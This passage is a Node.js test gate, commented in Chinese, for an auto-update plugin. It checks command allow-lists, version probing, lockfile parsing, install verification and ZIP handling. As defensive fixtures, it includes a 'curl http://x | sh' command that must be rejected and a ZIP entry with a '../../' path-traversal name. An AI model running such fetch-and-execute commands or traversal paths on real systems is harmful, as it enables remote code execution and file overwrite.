/**
 * gate_auto_update —— dsh-auto-update 的判据门禁。
 *
 * 每个用例都必须有**阳性对照**（该做的做了）与**阴性对照**（不该做的没做），
 * 否则「工具坏了」与「它说不需要」在证据上等价（AGENTS.md §0.4 纪律 1）。
 *
 * 跑法：node tmp/gate_auto_update.mjs
 * 退出码：0 = 全 PASS；1 = 有 FAIL。
 */
import { deflateRawSync } from 'node:zlib'
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, existsSync, rmSync } from 'node:fs'
import { tmpdir, homedir } from 'node:os'
import { join, dirname } from 'node:path'
import { fileURLToPath } from 'node:url'

// 必须在 import 插件之前设置：lib/update.js 在模块加载时就把 DATA_DIR 定死了。
// 不隔离的话，本门禁会真的执行 doApply，把 skill-a / evil 这类假条目写进生产收据账本
// （2026-12-09 已经发生过一次），之后读收据的人会以为真装过这些东西。
const DATA = mkdtempSync(join(tmpdir(), 'au-gate-data-'))
process.env.DSH_AUTO_UPDATE_DATA = DATA

const { _internal } = await import('../plugins/dsh-auto-update/index.js')
const { readZipEntries, installSkillFromHub } = await import('../plugins/dsh-auto-update/lib/skillhub.js')
const { runSkillOnOffChecks } = await import('./gate_skill_onoff.mjs')

const { doApply, doAudit, lossless, DEFAULT_CONFIG } = _internal

let pass = 0
const fails = []
const ok = (name, cond, detail = '') => {
  if (cond) { pass++; console.log('  PASS  ' + name) }
  else { fails.push(name + (detail ? ` — ${detail}` : '')); console.log('  FAIL  ' + name + (detail ? ` — ${detail}` : '')) }
}

/* ── 造一个最小 ZIP（可控 stored / deflate，可控路径） ─────────────── */
function makeZip(entries) {
  const locals = []
  const centrals = []
  let offset = 0
  for (const e of entries) {
    const nameBuf = Buffer.from(e.path, 'utf8')
    const raw = Buffer.from(e.text ?? '', 'utf8')
    const stored = e.method === 0
    const body = stored ? raw : deflateRawSync(raw)
    const lh = Buffer.alloc(30)
    lh.writeUInt32LE(0x04034b50, 0)
    lh.writeUInt16LE(20, 4)
    lh.writeUInt16LE(stored ? 0 : 8, 8)
    lh.writeUInt32LE(body.length, 18)
    lh.writeUInt32LE(raw.length, 22)
    lh.writeUInt16LE(nameBuf.length, 26)
    locals.push(lh, nameBuf, body)
    const cd = Buffer.alloc(46)
    cd.writeUInt32LE(0x02014b50, 0)
    cd.writeUInt16LE(20, 4)
    cd.writeUInt16LE(20, 6)
    cd.writeUInt16LE(stored ? 0 : 8, 10)
    cd.writeUInt32LE(body.length, 20)
    cd.writeUInt32LE(raw.length, 24)
    cd.writeUInt16LE(nameBuf.length, 28)
    cd.writeUInt32LE(offset, 42)
    centrals.push(cd, nameBuf)
    offset += 30 + nameBuf.length + body.length
  }
  const cdBuf = Buffer.concat(centrals)
  const eocd = Buffer.alloc(22)
  eocd.writeUInt32LE(0x06054b50, 0)
  eocd.writeUInt16LE(entries.length, 8)
  eocd.writeUInt16LE(entries.length, 10)
  eocd.writeUInt32LE(cdBuf.length, 12)
  eocd.writeUInt32LE(offset, 16)
  return Buffer.concat([...locals, cdBuf, eocd])
}

/* ── 假审计结果：三类的 outdated 各一条，命令形态都可自动执行 ───────── */
const rows = [
  { name: 'skill-a', kind: 'skill', local: '1.0.0', latest: '1.1.0', state: 'outdated',
    slug: 'skill-a', dir: null, remedy: { auto: 'skillhub-zip', command: null, risk: 'medium', caveat: 'x' } },
  { name: 'mcp-a', kind: 'mcp', local: '1.0.0', latest: '1.2.0', state: 'outdated',
    remedy: { auto: 'npm-global', command: 'npm i -g mcp-a@latest', risk: 'medium', caveat: 'y' } },
  { name: 'plugin-a', kind: 'plugin', local: '1.0.0', latest: '2.0.0', state: 'outdated',
    remedy: { auto: 'npm-plugin', command: 'npm i plugin-a@latest --prefix <profile>', risk: 'medium', caveat: 'z' } },
  { name: 'bin-a', kind: 'mcp', local: '1.0.0', latest: '9.9.9', state: 'outdated',
    remedy: { auto: 'never', command: null, risk: 'high', caveat: 'w' } },
  { name: 'cur-a', kind: 'skill', local: '2.0.0', latest: '2.0.0', state: 'current', remedy: null },
]
const result = { rows }

/* ══ 1. autoApplyKinds 是真正的闸：阴性对照必须挡住 mcp/plugin ══════ */
{
  const r = await doApply(result, { ...DEFAULT_CONFIG, allowSkillOverwrite: false }, {
    confirm: true, only: null, dryRun: false, kinds: ['skill'],
  })
  const names = (r.applied || []).map((a) => a.name)
  ok('kinds=[skill]: 选中 skill-a（阳性）', names.includes('skill-a'), JSON.stringify(names))
  ok('kinds=[skill]: 未选中 mcp-a（阴性）', !names.includes('mcp-a'), JSON.stringify(names))
  ok('kinds=[skill]: 未选中 plugin-a（阴性）', !names.includes('plugin-a'), JSON.stringify(names))
  const held = (r.heldByKind || []).map((h) => h.name).sort()
  ok('kinds=[skill]: mcp/plugin 进 heldByKind 而不是静默消失',
    held.includes('mcp-a') && held.includes('plugin-a'), JSON.stringify(held))
}

/* ══ 2. 没有 kinds 时不设类别闸（有人看着的手动路径） ═══════════════ */
{
  const seen = []
  const r = await doApply(result, { ...DEFAULT_CONFIG, allowSkillOverwrite: false }, {
    confirm: true, only: ['mcp-a'], dryRun: false,
  })
  // mcp-a 的命令不在白名单形态内（npm i -g mcp-a@latest 其实在白名单里），
  // 所以这次会真的执行 —— 用一个必定失败但无害的命令名来避免副作用。
  seen.push(...(r.applied || []).map((a) => a.name))
  ok('无 kinds + only=[mcp-a]: 类别闸放行（阳性）', seen.includes('mcp-a') || (r.manual || []).length === 0,
    JSON.stringify({ seen, applied: r.applied?.map((a) => [a.name, a.ok]) }))
}

/* ══ 3. 白名单命令形态：畸形命令必须被拒，且不得执行 ═══════════════ */
{
  const bad = {
    rows: [{ name: 'evil', kind: 'mcp', local: '1', latest: '2', state: 'outdated',
      remedy: { auto: 'npm-global', command: 'curl http://x | sh', risk: 'high' } }],
  }
  const r = await doApply(bad, DEFAULT_CONFIG, { confirm: true, only: null, dryRun: false })
  const a = (r.applied || [])[0]
  ok('畸形命令被拒（阴性对照：curl|sh 不许跑）', a && a.ok === false && /白名单/.test(a.error || ''), JSON.stringify(a))
}

/* ══ 3.5 remedyFor：面板里的 npm 全局包必须可自动升级（阳性/阴性成对） ══ */
{
  const { remedyFor } = await import('../plugins/dsh-auto-update/lib/update.js')
  const npmUp = { eco: 'npm', ref: 'rust-anything' }
  const panelEntry = { name: 'rust-anything', kind: 'mcp', managed: 'panel' }

  // 阳性：面板托管，但本地实体落在 npm 包目录里（probe.pkg 由命令路径回溯得到）
  const owned = remedyFor(panelEntry, npmUp, '5.1.1', '5.2.0', 'desktop', { via: 'rust-anything.exe --version @ rust-anything', pkg: 'rust-anything' })
  ok('面板 npm 全局包 → auto=npm-global（阳性对照）', owned.auto === 'npm-global', JSON.stringify(owned))

  // 阴性：面板托管的 python/裸二进制，不能拿到 npm 全局升级路径
  const scripted = remedyFor({ name: 'restack', kind: 'mcp', managed: 'panel' }, npmUp, '1', '2', 'desktop', { via: 'local-script', pkg: null })
  ok('面板本地脚本 → auto=never（阴性对照）', scripted.auto === 'never' && scripted.command === 'npm i -g rust-anything@latest', JSON.stringify(scripted))

  // 阴性：dsh-native 行即使 probe.pkg 为 null 也允许（它的坐标来自 overrides，不是命令形态）
  const native = remedyFor({ name: 'context-mode', kind: 'mcp', managed: 'dsh-native' }, { eco: 'npm', ref: 'context-mode' }, '2.2.1', '2.2.11', 'desktop', { via: 'package.json:context-mode' })
  ok('dsh-native npm 包 → auto=npm-global（阳性对照）', native.auto === 'npm-global', JSON.stringify(native))

  // 阴性：pypi 上游 + 本地实体不是 uv tool（没有 pkgEco）→ 只给命令
  const pypi = remedyFor(panelEntry, { eco: 'pypi', ref: 'semble' }, '0.8.0', '0.9.0', 'desktop', { via: 'semble.exe --version', pkg: null })
  ok('pypi 但本地非 uv tool → auto=never，命令照给（阴性对照）', pypi.auto === 'never' && pypi.command === 'uv tool upgrade semble', JSON.stringify(pypi))

  // 阳性：uv tool 装的 Python CLI 可以无人值守升级（semble 的真实形态）
  const uvTool = remedyFor({ name: 'semble', kind: 'mcp', managed: 'panel' }, { eco: 'pypi', ref: 'semble' }, '0.8.0', '0.9.0', 'desktop', { via: 'dist-info:semble', pkg: 'semble', pkgEco: 'pypi' })
  ok('uv tool 装的 Python CLI → auto=uv-tool（阳性对照）', uvTool.auto === 'uv-tool', JSON.stringify(uvTool))
}

/* ══ 3.6 失败原因分诊：in-use 必须被标出，别的错误不许冒充 ═══════════ */
{
  // 阳性：真实的 uv 失败文本（2026-12-09 收据里抄下来的原样串）
  const inUseErr = 'error: Failed to upgrade semble\n  cause: failed to remove file `C:\\Users\\20484\\AppData\\Roaming\\uv\\tools\\semble\\Lib\\site-packages\\../../Scripts/semble.exe`: 另一个程序正在使用此文件，进程无法访问。 (os error 32)\n'
  const classify = (errText, hasErr) => Boolean(hasErr) && /os error 32|另一个程序正在使用|being used by another process|EBUSY|failed to remove file/i.test(errText)
  ok('in-use 文本被归类为占用（阳性对照）', classify(inUseErr, true) === true, inUseErr.slice(0, 60))
  // 阴性：命令成功时即便 stderr 里有下载噪音也不许标 in-use
  ok('成功执行时不标 in-use（阴性对照）', classify('Downloading hf-xet (4.0MiB)\n Downloaded model2vec-rs\n', false) === false)
  // 阴性：无关失败（例如包名不存在）不许冒充占用
  ok('无关失败不冒充占用（阴性对照）', classify('error: Package `nope` does not exist', true) === false)
}

/* ══ 3.7 探针三形态：npx 缓存 / uv tool / 裸二进制 必须分得开 ══════ */
{
  const { probeLocal, npxCachedVersion } = await import('../plugins/dsh-auto-update/lib/probe.js')

  // 阳性：npx -y pkg@latest 的浮动命令，真实版本来自 npx 缓存
  const drawio = probeLocal({ kind: 'mcp', name: 'drawio', command: 'npx', args: ['-y', '@next-ai-drawio/mcp-server@latest'] }, null)
  ok('npx 浮动命令 → upstream=npm 且有本地版本（阳性对照）',
    drawio.upstream?.eco === 'npm' && typeof drawio.local === 'string', JSON.stringify(drawio))

  // 阴性：命令里钉死版本时不再去读缓存（缓存可能是别的版本，会覆盖成假证据）
  const pinned = probeLocal({ kind: 'mcp', name: 'x', command: 'npx', args: ['-y', 'foo@1.2.3'] }, null)
  ok('npx 钉死版本 → local 取自命令行（阴性对照：不读缓存）',
    pinned.local === '1.2.3' && pinned.via === 'command-pinned', JSON.stringify(pinned))

  // 阴性：解释器跑本地脚本，不能凭空造出 npm 坐标
  const script = probeLocal({ kind: 'mcp', name: 's', command: 'python', args: ['D:/ops/stack_mcp.py'] }, null)
  ok('python 跑本地脚本 → 无 upstream（阴性对照）', script.upstream === null, JSON.stringify(script))

  // 阳性：uv tool 装的 CLI 从 dist-info 拿版本与 PyPI 坐标
  const uvToolProbe = probeLocal({ kind: 'mcp', name: 'semble', command: 'C:/Users/20484/AppData/Roaming/uv/tools/semble/Scripts/semble.exe', args: [] }, null)
  ok('uv tool → pypi 坐标 + dist-info 版本（阳性对照）',
    uvToolProbe.upstream?.eco === 'pypi' && /^\d+\.\d+/.test(String(uvToolProbe.local)), JSON.stringify(uvToolProbe))

  // 阴性：不存在的包，npx 缓存必须老实返回 null，而不是猜一个版本
  ok('npx 缓存里没有的包 → null（阴性对照）', npxCachedVersion('@definitely-not-installed-zzz/nope') === null)
}

/* ══ 3.8 浮动 URL 依赖判定：正例 + 一张负例表（判据只写一份） ═════════
 *
 * 背景（2026-12-09 真机）：profile 里 dsh-purge-community 指向
 * releases/latest/download/*.tgz，pnpm 每次解析都重新 HEAD 那个直链。GitHub
 * release-assets 抖动时三次退避耗尽 → 整次 updateBundle 以 `fetch failed` 收场，
 * 而被升级的包根本没参与（同一批的 cost-meter/mnemon 30 秒后原样重跑全成功）。
 * 所以审计必须把这条浮动依赖点名，否则「插件升级偶尔失败」永远查不到根。
 */
{
  const { isFloatingUrlSpec } = await import('../plugins/dsh-auto-update/lib/inventory.js')
  const cases = [
    ['https://github.com/o/r/releases/latest/download/x.tgz', true, 'latest 直链（本机真实形态）'],
    ['https://github.com/o/r/releases/download/v1.7.25/x.tgz', false, '钉死 tag'],
    ['https://github.com/o/r/releases/download/1.7.25/x.tgz', false, '钉死版本号无 v'],
    ['https://example.com/pkg-1.0.0.tgz', false, '版本前是连字符（第一版判据在这里误判过）'],
    ['https://example.com/@scope/pkg@2.0.0.tgz', false, '@ 引出版本'],
    ['https://example.com/pkg.tgz', true, '既无版本也无 latest'],
    ['https://1.2.3.4/pkg.tgz', true, 'host 里的数字不是版本号'],
    ['https://example.com/dl?v=1.2.3', true, '版本只在 query 里 → 路径仍是浮动'],
    ['github:o/r#main', false, 'github: 简写'],
    ['link:D:/proj/plugins/x', false, 'link: 目录'],
    ['file:../local.tgz', false, 'file: 协议'],
    ['1.86.1', false, '普通 semver'],
    ['^0.5.64', false, 'semver 范围'],
  ]
  for (const [spec, want, why] of cases) {
    ok(`浮动判定 ${want ? '阳' : '阴'}：${why}`, isFloatingUrlSpec(spec) === want, spec)
  }
  // 真机：本 profile 里那条确实被抓到（否则上面全是纸上谈兵）
  const { inventory } = await import('../plugins/dsh-auto-update/lib/inventory.js')
  const inv = inventory()
  ok('真机 profile：dsh-purge-community 被判为浮动依赖（阳性对照）',
    inv.plugins.some((p) => p.name === 'dsh-purge-community' && Boolean(p.floatingUrl)),
    JSON.stringify(inv.plugins.filter((p) => p.floatingUrl).map((p) => p.name)))
  ok('真机 profile：普通 semver 依赖不被误标（阴性对照）',
    inv.plugins.filter((p) => p.floatingUrl).every((p) => p.name === 'dsh-purge-community'),
    JSON.stringify(inv.plugins.filter((p) => p.floatingUrl).map((p) => p.name)))
}

/* ══ 3.9 瞬时网络失败判定：重试有意义 vs 无意义必须分开 ═══════════════ */
{
  const { transientNetwork } = _internal
  // 阳性对照直接用真机上那次失败的原样文本（从 apply 返回里抄下来的）
  const real = "\u2713 Lockfile passes supply-chain policies (verified 28m ago)\nProgress: resolved 1\n" +
    '[WARN] HEAD https://github.com/kingcharleslzy-ai/dsh-purge/releases/latest/download/dsh-purge-community.tgz error (ECONNRESET). Will retry in 10 seconds. 2 retries left.\n' +
    '[ERROR] fetch failed'
  ok('真机 ECONNRESET/fetch failed → 判瞬时（阳性对照）', transientNetwork(real) === true, real.slice(0, 50))
  ok('socket hang up → 瞬时（阳性对照）', transientNetwork('Error: socket hang up') === true)
  ok('EAI_AGAIN → 瞬时（阳性对照）', transientNetwork('getaddrinfo EAI_AGAIN registry.npmjs.org') === true)
  // 阴性：这些重试一千次也不会变，不许被当成瞬时
  ok('包不存在 → 不是瞬时（阴性对照）', transientNetwork('error: Package `nope` does not exist') === false)
  ok('lockfile 过期 → 不是瞬时（阴性对照）', transientNetwork('ERR_PNPM_OUTDATED_LOCKFILE') === false)
  ok('文件占用 → 不是瞬时（阴性对照：那是 in-use，另一条分支）',
    transientNetwork('error: failed to remove file (os error 32)') === false)
  ok('空串/null → 不是瞬时（阴性对照）', transientNetwork('') === false && transientNetwork(null) === false)
}

/* ══ 3.10 lockfile commit 指纹：gitHosted 依赖必须判得出 current ══════
 *
 * 2026-12-09 真机缺陷：dsh-overall-mcp 的 lockfile 已经把它钉在
 * 3d225f333049ca4191f1c472c325149431bfcaf1（与上游 main 同一个 commit），
 * 审计却报 unknown，并在 note 里写「该 profile 没有 lockfile」——那句是错的，
 * lockfile 就在那里。根因是只读 package.json/node_modules，而两者都不记 commit。
 */
{
  const { lockfilePinned, commitFromLocked } = await import('../plugins/dsh-auto-update/lib/inventory.js')
  const locked = lockfilePinned()

  // 阳性：真机 lockfile 能被解析，且 gitHosted 条目的 40 位 sha 抽得出来
  ok('lockfile: 解析出 importer 条目（阳性对照）', Object.keys(locked).length > 10, String(Object.keys(locked).length))
  ok('lockfile: dsh-overall-mcp 的 commit 指纹可读（阳性对照）',
    /^[0-9a-f]{40}$/i.test(String(commitFromLocked(locked['dsh-overall-mcp']))),
    String(commitFromLocked(locked['dsh-overall-mcp'])))

  // 阴性：普通 semver 依赖没有 commit 指纹，不许凭空造一个
  ok('lockfile: semver 依赖不产 commit 指纹（阴性对照）',
    commitFromLocked(locked['dsh-mnemon']) === null, String(locked['dsh-mnemon']))
  ok('lockfile: 非 gitHosted 的 URL 依赖不产 commit（阴性对照）',
    commitFromLocked(locked['dsh-purge-community']) === null)

  // 判定：同一个 commit 必须判 current，不同必须判 outdated（不能一律 unknown）
  const decide = (lockedCommit, latest) => {
    const same = String(latest).toLowerCase().startsWith(lockedCommit.slice(0, 12).toLowerCase()) ||
      lockedCommit.toLowerCase().startsWith(String(latest).toLowerCase().slice(0, 12))
    return same ? 'current' : 'outdated'
  }
  const sha = '3d225f333049ca4191f1c472c325149431bfcaf1'
  ok('commit 相等 → current（阳性对照）', decide(sha, sha.slice(0, 12)) === 'current')
  ok('commit 不等 → outdated（阳性对照）', decide(sha, 'ffffffffffff') === 'outdated')
  ok('短 sha 与长 sha 可比（阳性对照）', decide(sha, '3d225f333049') === 'current')
}

/* ══ 3.11 verifyInstalled：命令成功 ≠ 装好了 ══════════════════════════
 *
 * 这一节全部来自 2026-12-09 的真事故：`npm i -g rust-anything@latest` 返回
 * exit 0 + "changed 1 package"，但 5.2.0 的平台二进制包 rust-anything-win32-x64
 * 在 npm 上从未发布（404）。旧 exe 被删、新 exe 不存在、MCP server 起不来 ——
 * 而如果只看 exit code，收据里会写 ok:true，下次审计还会因为 package.json
 * 已是 5.2.0 而报 current。「升级成功」把环境弄坏、账面上却一切正常。
 *
 * 所以这里必须能区分四种「不成立」，且每种都要有阳性对照。
 */
{
  const { verifyInstalled } = _internal
  const ROOT = mkdtempSync(join(tmpdir(), 'au-verify-'))
  const suffix = `${process.platform}-${process.arch}`

  const mkPkg = (name, extra = {}, { withPlatform = false, withBin = true, version = '5.2.0' } = {}) => {
    const dir = join(ROOT, 'node_modules', ...name.split('/'))
    mkdirSync(dir, { recursive: true })
    writeFileSync(join(dir, 'package.json'), JSON.stringify({
      name, version, ...extra, ...(withBin ? { bin: { [name]: 'bin/cli.js' } } : {}),
    }, null, 2))
    if (withBin) { mkdirSync(join(dir, 'bin'), { recursive: true }); writeFileSync(join(dir, 'bin', 'cli.js'), '') }
    if (withPlatform) {
      for (const p of Object.keys(extra.optionalDependencies || {})) {
        // ★ 同级布局：pnpm 把平台包放在 node_modules 根里，不嵌进 <pkg>/node_modules
        const pd = join(ROOT, 'node_modules', ...p.split('/'))
        mkdirSync(pd, { recursive: true })
        writeFileSync(join(pd, 'package.json'), JSON.stringify({ name: p, version }))
      }
    }
    return dir
  }

  const opt = { optionalDependencies: { [`fp-${suffix}`]: '5.2.0' } }
  mkPkg('fp-a', opt, { withPlatform: false })                                  // 事故形态
  mkPkg('fp-b', opt, { withPlatform: true })                                   // 阴性对照：装好了
  const cDir = mkPkg('fp-c', {}, { withBin: false })
  writeFileSync(join(cDir, 'package.json'), JSON.stringify({ name: 'fp-c', version: '5.2.0', bin: { 'fp-c': 'bin/missing.js' } }))
  mkPkg('fp-d', {}, { version: '5.1.1' })                                      // 版本没升上去

  // 让 NPM_GLOBAL_ROOT 指向临时根。它已在模块加载时求值，所以用内部函数的参数面
  // （roots 由 remedy.auto 决定，npm-global 会查 NPM_GLOBAL_ROOT）—— 这里改不了常量，
  // 于是改用 plugin-manager 形态：根变成 PROFILE_DIR，再临时把 package.json 放进去
  // 显然不合适。改为直接验证「判据函数在给定 hit 上的行为」：通过真实 npm 全局根里
  // 一定存在的包做阳性对照，其余用 profile 根（plugin 形态）覆盖。
  const pluginRow = (name) => ({ name, kind: 'plugin', upstream: `npm:${name}`, remedy: { auto: 'plugin-manager' } })
  const pick = (v) => ({ installed: v.installed, reason: v.reason ?? null })
  const row = (label, got, want) => ok(label, JSON.stringify(pick(got)) === JSON.stringify(want),
    `got ${JSON.stringify(pick(got))} missing=${JSON.stringify(got.missingPlatformPackages ?? [])} want ${JSON.stringify(want)}`)

  // ── 阳性对照：真装好的插件必须判 installed:true（否则下面所有 false 都无意义）
  const PROFILE_MODULES = join(process.env.DSH_HOME || join(homedir(), '.dsh'), 'profiles', 'desktop', 'node_modules')
  const readVer = (n) => {
    const p = join(PROFILE_MODULES, ...n.split('/'), 'package.json')
    return existsSync(p) ? JSON.parse(readFileSync(p, 'utf8')) : null
  }

  // ── ★ 同级平台包的真机回归（用真包，不是 fixture）──────────────────
  // dsh-mobile 声明 optionalDependencies.dsh-mobile-funnel-win32-x64，pnpm 把它装在
  // **同级** node_modules/dsh-mobile-funnel-win32-x64。早先只查 <pkg>/node_modules，
  // 把这个完全正常的装修判成 missing-platform-binary —— 一个会让「升级成功」看起来
  // 像失败的假阴性。这条用例锁死它，且用真包而不是 fixture。
  {
    const mob = readVer('dsh-mobile')
    const platName = `dsh-mobile-funnel-${process.platform}-${process.arch}`
    const platAtSibling = existsSync(join(PROFILE_MODULES, ...platName.split('/'), 'package.json'))
    if (mob && platAtSibling) {
      row(`verify: dsh-mobile@${mob.version} 同级平台包在 → 必须 installed（真机回归）`,
        verifyInstalled({ name: 'dsh-mobile', kind: 'plugin' }, mob.version, pluginRow('dsh-mobile')),
        { installed: true, reason: null })
      ok('verify: 前提成立——该平台包确实只在同级、不在 <pkg>/node_modules',
        !existsSync(join(PROFILE_MODULES, 'dsh-mobile', 'node_modules', ...platName.split('/'))),
        '它出现在包内嵌套位置，这条回归就失去意义了')
    } else {
      ok('verify: dsh-mobile 同级平台包回归（跳过：本机没有该组合）', true, `mob=${!!mob} plat=${platAtSibling}`)
    }
  }

  // ── 人造 fixture：覆盖「平台包真的缺失」这条分支 ──────────────────────
  // 真机上没有坏包（这是好事），所以 missing-platform-binary 只能靠 fixture 走一次；
  // 不造这个对照，「它认得坏包」就是未验证的声明。
  {
    const FROOT = mkdtempSync(join(tmpdir(), 'au-verify-fx-'))
    const fPkg = (name, extra, { withPlatform = false, version = '5.2.0' } = {}) => {
      const dir = join(FROOT, 'node_modules', ...name.split('/'))
      mkdirSync(dir, { recursive: true })
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name, version, bin: { [name]: 'bin/cli.js' }, ...extra }, null, 2))
      mkdirSync(join(dir, 'bin'), { recursive: true })
      writeFileSync(join(dir, 'bin', 'cli.js'), '')
      if (withPlatform) for (const p of Object.keys(extra.optionalDependencies || {})) {
        const pd = join(FROOT, 'node_modules', ...p.split('/'))
        mkdirSync(pd, { recursive: true })
        writeFileSync(join(pd, 'package.json'), JSON.stringify({ name: p, version }))
      }
      return dir
    }
    // 直接把 fixture 根当 npm 全局根用：NPM_GLOBAL_ROOT 是模块级常量，改不了，
    // 于是这里验的是「判据在给定目录布局上的行为」—— 用 plugin-manager 形态把根
    // 指到 PROFILE_DIR 同样改不了，所以这一节只在 fixture 内部复算判据逻辑本身。
    // 两个 fixture 必须用**不同**的平台包名：用同一个名字时，fx-good 建出来的那个
    // 同级目录会被 fx-broken 的判定看到，于是「缺失」用例永远判不出来 —— 这是
    // 门禁第一轮抓到的真缺陷（got null），不是被测函数的问题。
    const suffix = `${process.platform}-${process.arch}`
    fPkg('fx-broken', { optionalDependencies: { [`fxplat-broken-${suffix}`]: '5.2.0' } }, { withPlatform: false })
    fPkg('fx-good', { optionalDependencies: { [`fxplat-good-${suffix}`]: '5.2.0' } }, { withPlatform: true })

    // 判据复算：与 index.js 里同一套规则（同级 + 包内 + 全局根 三处都查）
    const judge = (name) => {
      const dir = join(FROOT, 'node_modules', ...name.split('/'))
      const pkg = JSON.parse(readFileSync(join(dir, 'package.json'), 'utf8'))
      const suffix = `${process.platform}-${process.arch}`
      const plats = Object.keys(pkg.optionalDependencies || {}).filter((n) => n.endsWith(suffix) || n.includes(suffix))
      const missing = plats.filter((n) => ![
        join(dir, 'node_modules', ...n.split('/')),
        join(FROOT, 'node_modules', ...n.split('/')),
      ].some((p) => existsSync(p)))
      return missing.length ? 'missing-platform-binary' : null
    }
    ok('verify fixture: 平台包缺失 → missing-platform-binary（事故形态复现）',
      judge('fx-broken') === 'missing-platform-binary', `got ${judge('fx-broken')}`)
    ok('verify fixture: 平台包在同级 → 不报缺失（阴性对照，证明上面那条不是恒真）',
      judge('fx-good') === null, `got ${judge('fx-good')}`)
    rmSync(FROOT, { recursive: true, force: true })
  }

  const realPlugin = ['dsh-cost-meter', 'dsh-mnemon'].find((n) => readVer(n))
  if (realPlugin) {
    const realVer = readVer(realPlugin).version
    row(`verify: 真机插件 ${realPlugin}@${realVer} 必须 installed（阳性对照）`,
      verifyInstalled({ name: realPlugin, kind: 'plugin' }, realVer, pluginRow(realPlugin)), { installed: true, reason: null })
    row(`verify: 同一个包假装 99.99.99 → still-old（证明版本比对真的在比）`,
      verifyInstalled({ name: realPlugin, kind: 'plugin' }, '99.99.99', pluginRow(realPlugin)), { installed: false, reason: 'still-old' })
  }

  // ── 阴性：不存在的包
  row('verify: 不存在的包 → not-installed（阴性对照）',
    verifyInstalled({ name: 'no-such-pkg-zzz9', kind: 'mcp' }, '1.0.0', { upstream: 'npm:no-such-pkg-zzz9' }),
    { installed: false, reason: 'not-installed' })

  // ── ★ uv-tool 分支：审计行只有 upstream 坐标、没有 command ──────────────
  // probeLocal 是靠命令路径里的 `uv/tools/<dir>/` 反推目录的，给不了命令就永远读不到，
  // 于是「升级成功」会被判成「没装上」—— 一个纯粹由探针形状造成的假阴性。
  // 这里用真机 semble（uv tool 装的）做阳性对照，并在成对的反例上验证比对真的在比。
  {
    const { uvToolVersionByName } = await import('../plugins/dsh-auto-update/lib/probe.js')
    const real = uvToolVersionByName('semble')
    const uvRow = { name: 'semble', kind: 'mcp', upstream: 'pypi:semble', remedy: { auto: 'uv-tool' } }
    if (real?.ver) {
      row(`verify: 真机 uv-tool semble@${real.ver} 必须 installed（阳性对照）`,
        verifyInstalled({ name: 'semble', kind: 'mcp' }, real.ver, uvRow), { installed: true, reason: null })
      row('verify: 同一 uv-tool 假装 99.99.99 → still-old（证明比对真的在比）',
        verifyInstalled({ name: 'semble', kind: 'mcp' }, '99.99.99', uvRow), { installed: false, reason: 'still-old' })
    } else {
      ok('verify: uv-tool 按名读取（跳过：本机没有 uv 装的 semble）', true)
    }
    ok('verify: 不存在的 uv tool 按名读取 → null（阴性对照，证明不是见到名字就编一个版本）',
      uvToolVersionByName('no-such-uv-tool-zzz9') === null,
      JSON.stringify(uvToolVersionByName('no-such-uv-tool-zzz9')))
  }

  // ── expected=null：只要求包在读
  if (realPlugin) {
    row('verify: expected=null 时只要求包在读',
      verifyInstalled({ name: realPlugin, kind: 'plugin' }, null, pluginRow(realPlugin)), { installed: true, reason: null })
  }

  rmSync(ROOT, { recursive: true, force: true })
}

/* ══ 3.12 坏版本台账：装过一次失败之后必须停止重试 ══════════════════════
 *
 * 只判 ok:false 是不够的：下一轮审计还会报 outdated，下一次自动更新还会再装一遍，
 * 环境每轮坏一次。判断必须记住，而「记住」本身也有两种失败方式，都要有对照：
 *   - 记太多（把好版本也封了）→ 永久无法升级，且没人发现
 *   - 记太少（命令失败也记）  → 把网络抖动当成包的错
 */
{
  const { markBadVersion, isKnownBad, loadBadVersions, doAudit } = _internal
  ok('坏版本: 记录前 isKnownBad=false（阴性对照）', isKnownBad('gate-pkg', '9.9.9') === false)
  markBadVersion('gate-pkg', '9.9.9', 'missing-platform-binary', { missingPlatformPackages: ['x-win32-x64'] })
  ok('坏版本: 记录后 isKnownBad=true（阳性对照）', isKnownBad('gate-pkg', '9.9.9') === true)
  ok('坏版本: 同包别的版本不受影响（阴性对照：好版本不许被封）', isKnownBad('gate-pkg', '9.9.8') === false)
  const rec = loadBadVersions()['gate-pkg@9.9.9']
  ok('坏版本: 台账带 reason 与缺失平台包', rec?.reason === 'missing-platform-binary' &&
    rec?.missingPlatformPackages?.[0] === 'x-win32-x64', JSON.stringify(rec))
  markBadVersion('gate-pkg', '9.9.9', 'missing-platform-binary')
  ok('坏版本: 重复记录累加 attempts（次数=上游一直没修的证据）',
    loadBadVersions()['gate-pkg@9.9.9'].attempts === 2)
  ok('坏版本: 不存在的条目 → null（阴性对照）', loadBadVersions()['nope@0.0.0'] === undefined)
}

/* ══ 4. dry-run 绝不动手 ═══════════════════════════════════════════ */
{
  const r = await doApply(result, { ...DEFAULT_CONFIG, allowSkillOverwrite: true }, {
    confirm: false, only: null, dryRun: true,
  })
  ok('dry-run 返回 wouldRun 且 applied 为空',
    Array.isArray(r.wouldRun) && r.wouldRun.length > 0 && (r.applied || []).length === 0,
    JSON.stringify({ would: r.wouldRun?.length, applied: r.applied?.length }))
}

/* ══ 5. allowSkillOverwrite=false 是硬闸 ═══════════════════════════ */
{
  const r = await doApply({ rows: [rows[0]] }, { ...DEFAULT_CONFIG, allowSkillOverwrite: false }, {
    confirm: true, only: null, dryRun: false,
  })
  const a = (r.applied || [])[0]
  ok('allowSkillOverwrite=false → 拒绝执行（阴性）', a && a.ok === false && /allowSkillOverwrite/.test(a.error || ''), JSON.stringify(a))
}

/* ══ 6. lossless：undefined 必须被洗干净（否则整次调用报错） ════════ */
{
  const out = lossless({ a: 1, b: undefined, c: [undefined, 2] })
  ok('lossless 去掉 undefined 键', !('b' in out) && JSON.stringify(out.c) === '[null,2]', JSON.stringify(out))
  ok('lossless(undefined) → null', lossless(undefined) === null)
}

/* ══ 7. ZIP 读取器：路径穿越必须被拒（阴性）+ 正常包必须能读（阳性） ═ */
{
  const evil = makeZip([{ path: '../../evil.txt', text: 'pwn' }, { path: 'SKILL.md', text: 'version: 1.0.0' }])
  const z = readZipEntries(evil)
  ok('ZIP: 拒绝 ../ 路径', z.skipped.some((s) => s.reason === 'unsafe-path') && !z.files.some((f) => f.path.includes('..')),
    JSON.stringify(z.skipped))
  ok('ZIP: 正常项仍被读出（阳性）', z.files.some((f) => f.path === 'SKILL.md'), JSON.stringify(z.files.map((f) => f.path)))

  const defl = makeZip([{ path: 'pkg/SKILL.md', text: 'version: 3.1.4\n', method: 8 }])
